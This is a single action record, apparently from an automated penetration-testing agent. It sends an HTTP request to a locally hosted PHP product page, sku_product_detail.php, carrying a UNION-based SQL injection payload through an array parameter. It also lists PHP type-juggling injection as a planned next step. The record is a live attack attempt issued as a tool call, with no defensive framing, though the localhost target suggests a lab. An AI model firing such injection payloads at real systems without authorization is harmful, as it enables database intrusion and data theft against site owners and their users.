# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try UNION-based SQL injection via array parameter in sku_product_detail.php id[]","directly_call_identifier":"test_sku_product_detail_array_sqli_union","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"id[]=1 UNION SELECT 1,2,3,4,5","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"next_movements":[{"id":"exploit_php_type_juggling_sqli","op":"doing"},{"id":"test_sku_product_detail_id_manipulation","op":"doing"}]}
```

